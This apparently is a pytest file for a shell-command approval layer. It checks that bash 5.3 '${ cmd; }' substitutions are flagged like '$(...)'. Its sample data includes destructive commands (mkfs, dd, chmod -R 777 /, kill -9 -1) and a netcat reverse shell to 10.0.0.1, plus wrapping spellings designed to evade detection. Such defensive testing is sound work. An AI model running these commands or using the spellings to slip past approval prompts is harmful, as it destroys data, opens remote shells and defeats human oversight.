"""bash 5.3 runs ``${ cmd; }`` and ``${| cmd; }`` as command substitutions, like ``$(cmd)``.

Whatever the approval and hardline layers flag inside ``$(...)`` they must flag inside those spellings
too, or ``echo ${ mkfs.ext4 /dev/sda1; }`` runs with no prompt (and past the yolo floor). Parameter
expansions (``${HOME}``, ``${#x}``) and single-quoted text stay data. Commands are only scanned, never run.
"""
import pytest

from approval.detection.patterns import (
    _hardline_fallback, detect_dangerous_command, detect_hardline_command)
from tests.approval import test_hardline_blocklist as blocklist

_DANGEROUS_SAMPLE = [
    "mkfs.ext4 /dev/sdb1", "dd if=/dev/zero of=disk.img", "kill -9 -1", "git reset --hard",
    "rm -rf ~/project", "find . -delete", "nc -e /bin/sh 10.0.0.1 4444", "chmod -R 777 /",
]
_SPELLINGS = ("echo ${{ {c}; }}", "echo ${{|{c}; }}", 'echo "${{ {c}; }}"', "x=${{\n{c}\n}}",
              "git commit -F - <<EOF\nnote ${{ {c}; }}\nEOF")


def _verdicts(command: str) -> tuple[bool, bool]:
    return detect_hardline_command(command)[0], detect_dangerous_command(command)[0]


def _corpus() -> list[str]:
    commands = [*blocklist._HARDLINE_BLOCK, *blocklist._COMMAND_POSITION_ROOT_WIPES, *_DANGEROUS_SAMPLE]
    return [c for c in dict.fromkeys(commands) if "\n" not in c and "}" not in c and ")" not in c]


@pytest.mark.parametrize("spelling", _SPELLINGS)
def test_brace_substitution_flags_what_dollar_paren_flags(spelling):
    misses = []
    for command in _corpus():
        hardline, dangerous = _verdicts(f"echo $({command})")
        wrapped = spelling.format(c=command)
        got = _verdicts(wrapped)
        if (hardline and not got[0]) or (dangerous and not (got[0] or got[1])):
            misses.append((wrapped, got))
        if hardline and not _hardline_fallback("\n".join(["grep -n x f"] * 3 + [wrapped])):
            misses.append(("fallback", wrapped))
    assert not misses, misses


@pytest.mark.parametrize(("generated", "dollar_paren"), [
    ("${ printf mkfs; } /dev/sda1", "$(printf mkfs) /dev/sda1"),
    ("${ echo reboot; }", "$(echo reboot)"),
    ("${| REPLY=reboot; }", "$(echo reboot)"),
])
def test_literal_output_naming_the_command_is_read_like_dollar_paren(generated, dollar_paren):
    assert any(_verdicts(dollar_paren)) and _verdicts(generated) == _verdicts(dollar_paren)


@pytest.mark.parametrize("body", [
    "if true; then {{ :; }}; fi; {c};", "for i in 1; do {{ :; }}; done; {c};", "if true; then {c}; fi", ": # ; }}\n {c};",
    ": # it's\n {c};", "cat <<E\n}}\nE\n{c};", "f() {{ :; }}; {c};", "echo ${{ {c}; }};", "echo ${{x#y}}; {c};",
    "echo '}}'; {c};", "printf '%s' \\}}; {c};", "rm {{a,b}}; {c};", "echo '\"'; {c};",
])
@pytest.mark.parametrize("command", ["reboot", "mkfs.ext4 /dev/sda1"])
def test_body_is_read_to_its_end(body, command):
    assert any(_verdicts('echo "${ ' + body.format(c=command) + ' }"')), body


@pytest.mark.parametrize("before", ['echo "${ x }"; ', 'echo "${ if true; then :; fi }"; ', "echo ${ date; }; ", 'echo ${ basename "${f}"; }; ',
                                    "echo ${ { :; }; }; "])
def test_command_after_a_substitution_is_still_read(before):
    assert _verdicts(before + "reboot")[0] and _verdicts(before + "mkfs.ext4 /dev/sda1")[1]
    assert _verdicts(before + "echo ${ reboot; }")[0] and _verdicts(before + 'echo "${ mkfs.ext4 /dev/sda1; }"')[1]


@pytest.mark.parametrize("command", [
    "echo ${HOME} mkfs", "echo ${#x} reboot", "echo '${ mkfs.ext4 /dev/sda1; }'",
    "echo ${ date; } mkfs is a word", "grep 'x ${ reboot; }' f",
    # A long script of them stays inside the scan budget.
    "echo ${ date +%s; } \"${ ls -la; }\"\n" * 300,
    "cat > t.js <<'EOF'\n" + "const s = `a ${ x } b`;\n" * 500 + "EOF", "echo ${ a }\n" * 400,  # templates
])
def test_parameter_expansions_and_quoted_text_stay_data(command):
    assert _verdicts(command) == (False, False)
